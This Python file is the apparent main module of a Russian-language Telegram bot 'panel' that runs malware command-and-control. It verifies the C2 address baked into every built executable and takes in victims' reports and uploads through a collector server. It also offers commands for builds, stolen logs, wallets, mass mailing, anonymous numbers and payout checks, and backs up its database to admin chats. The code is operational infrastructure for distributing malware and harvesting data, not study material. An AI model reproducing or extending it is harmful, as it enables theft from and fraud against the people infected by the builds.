from __future__ import annotations

import asyncio
import html
import logging
import sys

from aiogram import Bot, Dispatcher
from aiogram.client.default import DefaultBotProperties
from aiogram.client.telegram import TelegramAPIServer
from aiogram.enums import ParseMode
from aiogram.exceptions import TelegramBadRequest
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import BotCommand, ErrorEvent, FSInputFile
from aiohttp import web

from bot import handlers, preflight, texts
from bot.config import ConfigError, load_settings
from bot.db import Database
from bot.middleware import AccessMiddleware
from bot.services import backup, netcheck, tunnel
from bot.services.premium import PremiumSession
from bot.services.server import CollectorServer

log = logging.getLogger("panel")


async def _ship_snapshot(bot: Bot, settings, snapshot, tag: str) -> None:
    """Puts the snapshot into every admin chat: the copy a wiped disk cannot take.

    The local backups/ folder lives inside WORK_DIR, so a host without a
    persistent volume erases it together with panel.db. Telegram keeps it.
    """
    caption = (
        "🗄 <b>Бэкап панели</b>\n"
        f"<i>{tag}</i>\n"
        "\n"
        "<blockquote>заявки, сборки, логи — всё внутри\n"
        "файл не удаляй: с него восстанавливается панель</blockquote>"
    )
    for admin_id in settings.admin_ids:
        try:
            sent = await bot.send_document(
                admin_id,
                FSInputFile(snapshot, filename=snapshot.name),
                caption=caption,
            )
        except Exception as exc:  # noqa: BLE001 - one admin must not stop the rest
            log.warning("snapshot to %s failed: %s", admin_id, exc)
            continue
        # Pinned so a wiped container can find this copy again: getChat exposes
        # the pinned message without listing chat history, which Bot API cannot
        # do. A failed pin is only a downgrade to manual /restore.
        if sent is not None:
            try:
                await bot.pin_chat_message(
                    admin_id, sent.message_id, disable_notification=True
                )
            except Exception as exc:  # noqa: BLE001
                log.warning("pin snapshot in %s failed: %s", admin_id, exc)


async def _warn_endpoint(bot: Bot, settings) -> None:
    """Tells the admins at boot when the address every build embeds is dead.

    Without this the failure is silent in the way that matters: builds keep
    being made, payloads keep running, and nothing ever reaches the chat.
    """
    endpoint = netcheck.preferred(settings)
    if not endpoint:
        log.warning("C2_PUBLIC_URL is empty — every build would ship without an address")
        return

    verdict = await netcheck.check(
        endpoint, expected=netcheck.fingerprint(settings.api_secret)
    )
    if not verdict["issue"]:
        log.info("c2 %s answers /health, builds will deliver", endpoint)
        return

    log.error("c2 %s is unusable: %s", endpoint, verdict["issue"])
    # The ports go in the message: a proxy pointed at a port the panel does not
    # listen on answers 502/404 for a healthy bot, and that is the single most
    # common reason a deployment looks dead.
    ports = CollectorServer.ports(settings)
    text = (
        "🌐 <b>C2 не отвечает</b>\n"
        "<i>новые сборки ничего не пришлют</i>\n"
        "\n"
        "<blockquote>"
        f"🔗 <code>{html.escape(endpoint)}</code>\n"
        f"⚠️ {html.escape(verdict['issue'])}\n"
        f"🚪 порты панели: {', '.join(str(p) for p in ports)}"
        "</blockquote>\n"
        "\n"
        "🔍 подробнее — /c2\n"
        "🔁 поднять тоннель заново — /tunnel"
    )
    for admin_id in settings.admin_ids:
        try:
            await bot.send_message(admin_id, text)
        except Exception as exc:  # noqa: BLE001 - an unreachable admin is fine
            log.warning("c2 warning to %s failed: %s", admin_id, exc)


async def _announce_boot(bot: Bot, settings, me) -> None:
    """One line to the admins once the panel is actually polling.

    A panel that is up but mute looks identical to a panel that is dead from the
    outside. This message is the difference: no message means the boot stopped
    before polling, and the log line above says where.
    """
    text = (
        "🟢 <b>Панель на линии</b>\n"
        "\n"
        "<blockquote>"
        f"🤖 @{html.escape(me.username or '')}\n"
        f"🗂 {html.escape(str(settings.db_path))}\n"
        f"🛰 {html.escape(settings.c2_public_url or 'без C2')}"
        "</blockquote>"
    )
    for admin_id in settings.admin_ids:
        try:
            await bot.send_message(admin_id, text)
        except Exception as exc:  # noqa: BLE001 - a boot notice is not boot
            log.warning("boot notice to %s failed: %s", admin_id, exc)


async def _backup_loop(settings, bot: Bot) -> None:
    """Periodic panel.db snapshots; the interval comes from BACKUP_HOURS."""
    interval = max(settings.backup_hours, 0.0) * 3600
    if interval <= 0:
        return
    while True:
        await asyncio.sleep(interval)
        snapshot = await asyncio.to_thread(
            backup.snapshot,
            settings.db_path,
            settings.backups_dir,
            settings.backup_keep,
            "auto",
        )
        if snapshot is not None and settings.backup_telegram:
            await _ship_snapshot(bot, settings, snapshot, "по расписанию")


async def on_error(event: ErrorEvent) -> bool:
    """Last line of defence: a failed update answers instead of spinning forever."""
    log.exception("update failed: %s", event.exception)

    update = event.update
    reason = html.escape(str(event.exception)[:200])

    try:
        if update.callback_query is not None:
            await update.callback_query.answer(
                f"{texts.ERROR_HEAD}: {reason}", show_alert=True
            )
        elif update.message is not None:
            await update.message.answer(
                "<b>⚠️ Ошибка</b>\n"
                "\n"
                f"<blockquote><code>{reason}</code></blockquote>\n"
                "\n"
                "🔁 попробуй ещё раз или жми /start"
            )
    except Exception:  # noqa: BLE001 - never let the reporter throw
        pass

    return True


def _check() -> int:
    """`python -m bot --check` — the same report without a running panel."""
    report = preflight.check()
    print(preflight.summary(report))
    return 0 if report.ok else 1


async def _serve_diagnostics(reason: str) -> None:
    """Keeps the container alive so the reason is readable.

    A platform that sees the process exit reports "container not found" and
    hides the traceback; serving the reason on the routed port means the
    dashboard health check, a browser, and the log all show the same sentence.
    """
    report = preflight.check()
    for line in preflight.summary(report).splitlines():
        log.error("%s", line)
    if reason:
        log.error("панель не стартовала: %s", reason)

    body = preflight.page(report, reason)

    async def index(_: web.Request) -> web.Response:
        return web.Response(text=body, content_type="text/html", charset="utf-8")

    async def health(_: web.Request) -> web.Response:
        # 200 on purpose: an unhealthy probe makes some platforms restart the
        # container in a loop, hiding the page that explains why.
        return web.json_response({"ok": False, "problems": report.problems})

    app = web.Application()
    app.add_routes([web.get("/", index), web.get("/health", health)])

    runner = web.AppRunner(app)
    await runner.setup()
    try:
        site = web.TCPSite(runner, "0.0.0.0", preflight.port())
        await site.start()
        log.error("диагностика на :%s — исправь переменные и перезапусти", preflight.port())
    except OSError as exc:
        log.error("порт %s занят (%s) — диагностика только в логе", preflight.port(), exc)

    while True:
        await asyncio.sleep(3600)


async def main() -> None:
    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    )

    # Printed before anything else: on a hosted panel this is the first line of
    # the log, so "the bot runs but says nothing" can be told apart from "the
    # process never got this far".
    print("panel: boot, pid %d" % __import__("os").getpid(), flush=True)

    if "--check" in sys.argv[1:]:
        raise SystemExit(_check())

    try:
        settings = load_settings()
    except (ConfigError, SystemExit, OSError, ValueError) as exc:
        # Nothing to log to yet: the file lands inside WORK_DIR, which may be
        # the part that is broken. The diagnostic page carries the reason.
        log.error("старт отменён: %s", exc)
        await _serve_diagnostics(str(exc))
        return

    # The panel is started hidden by start.ps1, so stdout is a void: keep a real
    # file next to the database or every crash is invisible.
    from logging.handlers import RotatingFileHandler

    try:
        handler = RotatingFileHandler(
            settings.work_dir / "panel.log",
            maxBytes=5 * 1024 * 1024,
            backupCount=3,
            encoding="utf-8",
        )
    except OSError as exc:
        log.warning("panel.log недоступен (%s) — живу только на stdout", exc)
    else:
        handler.setFormatter(
            logging.Formatter("%(asctime)s %(levelname)s %(name)s: %(message)s")
        )
        logging.getLogger().addHandler(handler)

    # A host without a persistent volume starts every deploy on a blank disk.
    # Put the newest snapshot back before the bot opens the database, so the
    # join requests survive the redeploy that used to erase them.
    restored = backup.restore_if_empty(settings.db_path, settings.backups_dir)
    if restored is not None:
        log.warning("restored access/builds/logs from %s", restored.name)

    try:
        bot = Bot(
            token=settings.bot_token,
            default=DefaultBotProperties(parse_mode=ParseMode.HTML),
            session=PremiumSession(
                **(
                    {"api": TelegramAPIServer.from_base(settings.bot_api_base)}
                    if settings.bot_api_base
                    else {}
                )
            ),
        )
    except Exception as exc:  # noqa: BLE001 - aiogram validates the token here
        log.error("токен отвергнут: %s", exc)
        await _serve_diagnostics(f"токен отвергнут: {exc}")
        return
    if settings.bot_api_base:
        log.info(
            "Bot API: local server %s, documents up to %d MB ship whole",
            settings.bot_api_base,
            settings.upload_limit_mb,
        )

    # On a host whose disk is wiped on rebuild the local backups/ folder dies
    # with the database. The bot pins every snapshot in each admin chat, so the
    # newest pinned copy is downloaded back before the database is opened.
    if backup.people(settings.db_path) == 0:
        try:
            pulled = await backup.restore_from_telegram(bot, settings)
        except Exception as exc:  # noqa: BLE001 - a failed pull still lets the bot boot
            pulled = None
            log.warning("restore from pinned Telegram backup failed: %s", exc)
        if pulled is not None:
            log.warning("restored access/builds/logs from pinned Telegram backup")

    db = Database(settings.db_path)
    try:
        await db.connect()
    except (OSError, ValueError) as exc:
        # A locked database (network volume) or an unreadable file used to
        # exit the process, which reads as "container not found" on the host.
        log.error("база %s не открылась: %s", settings.db_path, exc)
        await _serve_diagnostics(f"база не открылась: {exc}")
        return
    await asyncio.to_thread(
        backup.snapshot,
        settings.db_path,
        settings.backups_dir,
        settings.backup_keep,
        "boot",
    )

    # /setc2 keeps its value in the database: a redeploy with a persistent disk
    # must not silently fall back to a dead address from an old .env. The value
    # is re-verified too — an address that is no longer this panel (the domain
    # started pointing at the hosting site, the container moved) must not keep
    # being baked into builds.
    saved_c2 = await db.get_setting("c2_url", "")
    if saved_c2:
        verdict = await netcheck.check(
            saved_c2, expected=netcheck.fingerprint(settings.api_secret)
        )
        if verdict["issue"]:
            log.error("saved C2 %s is unusable (%s) — dropping it", saved_c2, verdict["issue"])
            await db.set_setting("c2_url", "")
        else:
            netcheck.set_override(saved_c2)
            log.info("C2 from database: %s", saved_c2)
    else:
        guessed = netcheck.autodetect()
        if guessed:
            log.info("C2 autodetected from the platform: %s", guessed)

    dispatcher = Dispatcher(storage=MemoryStorage())

    access = AccessMiddleware(settings)
    dispatcher.message.outer_middleware(access)
    dispatcher.callback_query.outer_middleware(access)

    for router in (
        handlers.access.router,
        handlers.start.router,
        handlers.branding.router,
        handlers.build.router,
        handlers.check.router,
        handlers.invoice.router,
        handlers.merge.router,
        handlers.logs.router,
        handlers.mailer.router,
        handlers.mm.router,
        handlers.refinery.router,
        handlers.anon.router,
        handlers.snapshot.router,
        handlers.users.router,
        handlers.wallets.router,
        handlers.tunnel.router,
        handlers.fallback.router,
    ):
        dispatcher.include_router(router)

    dispatcher["db"] = db
    dispatcher["settings"] = settings
    dispatcher.errors.register(on_error)

    if not settings.admin_ids:
        log.warning("ADMIN_IDS is empty — nobody can approve join requests")
    if settings.open_access:
        log.warning("OPEN_ACCESS is on — the join-request gate is disabled")

    # The address gets baked into every exe; a dead one means silence, not an
    # error, so it is checked once at boot and reported loudly.
    await _warn_endpoint(bot, settings)

    # One round-trip that proves the token and the outbound path before the
    # polling loop hides a failure inside a traceback.
    try:
        me = await bot.get_me()
        log.info("вошёл как @%s (%s)", me.username, me.id)
    except Exception as exc:  # noqa: BLE001 - Unauthorized, DNS, proxy, timeout
        log.error("Telegram не принял токен: %s", exc)
        await _serve_diagnostics(f"Telegram не принял токен: {exc}")
        return

    collector = CollectorServer(settings, db, bot)
    try:
        await collector.start()
    except OSError as exc:
        # Port taken by an older instance: the panel still runs, only log intake is dead.
        log.error(
            "collector could not bind %s:%s (%s) — panel runs, but /report and /upload "
            "will not arrive until the port is free",
            settings.server_host,
            settings.server_port,
            exc,
        )

    backup_task = asyncio.create_task(_backup_loop(settings, bot), name="backup")
    try:
        await bot.delete_webhook(drop_pending_updates=True)
        try:
            await bot.set_my_commands(
                [
                    BotCommand(command="start", description="Открыть панель"),
                    BotCommand(command="menu", description="Меню"),
                    BotCommand(command="c2", description="Проверить адрес C2"),
                    BotCommand(command="setc2", description="Постоянный адрес C2"),
                    BotCommand(command="tunnel", description="Поднять туннель"),
                    BotCommand(command="backup", description="Скачать базу в чат"),
                    BotCommand(command="restore", description="Как восстановить базу"),
                    BotCommand(command="check", description="Создать чек на выплату"),
                    BotCommand(command="invoice", description="Инвойс-чек по шагам"),
                    BotCommand(command="mailer", description="Мейлер: SMTP и рассылки"),
                    BotCommand(command="wallets", description="Кошельки для зачисления"),
                    BotCommand(command="anon", description="Анон: анонимный номер"),
                ]
            )
        except TelegramBadRequest as exc:
            # A token without the command scope still polls; only the hint dies.
            log.warning("set_my_commands refused: %s", exc.message)
        log.info("boot: polling as @%s, db=%s", me.username, settings.db_path)
        print("panel: polling as @%s" % me.username, flush=True)
        await _announce_boot(bot, settings, me)
        # A rebuilt container starts on a blank disk: put a snapshot into the
        # admins' chat before the first join request arrives, so the copy that
        # survives a wipe is never older than this boot.
        if settings.backup_telegram:
            try:
                boot_snapshot = await asyncio.to_thread(
                    backup.snapshot,
                    settings.db_path,
                    settings.backups_dir,
                    settings.backup_keep,
                    "boot",
                )
                if boot_snapshot is not None and backup.people(boot_snapshot) > 0:
                    await _ship_snapshot(bot, settings, boot_snapshot, "на старте")
            except Exception as exc:  # noqa: BLE001 - a backup must not stop boot
                log.warning("boot snapshot failed: %s", exc)
        await dispatcher.start_polling(
            bot,
            allowed_updates=dispatcher.resolve_used_update_types(),
            db=db,
            settings=settings,
        )
    finally:
        backup_task.cancel()
        await asyncio.to_thread(
            backup.snapshot,
            settings.db_path,
            settings.backups_dir,
            settings.backup_keep,
            "shutdown",
        )
        await collector.stop()
        await db.close()
        await bot.session.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
    except SystemExit:
        raise
    except BaseException:  # noqa: BLE001 - nothing may die silently at boot
        import traceback

        traceback.print_exc()
        print("panel: boot failed, see the traceback above", flush=True)
        raise
    # SystemExit is deliberately not caught: `--check` reports through the exit
    # code, and a platform that runs the check reads it.
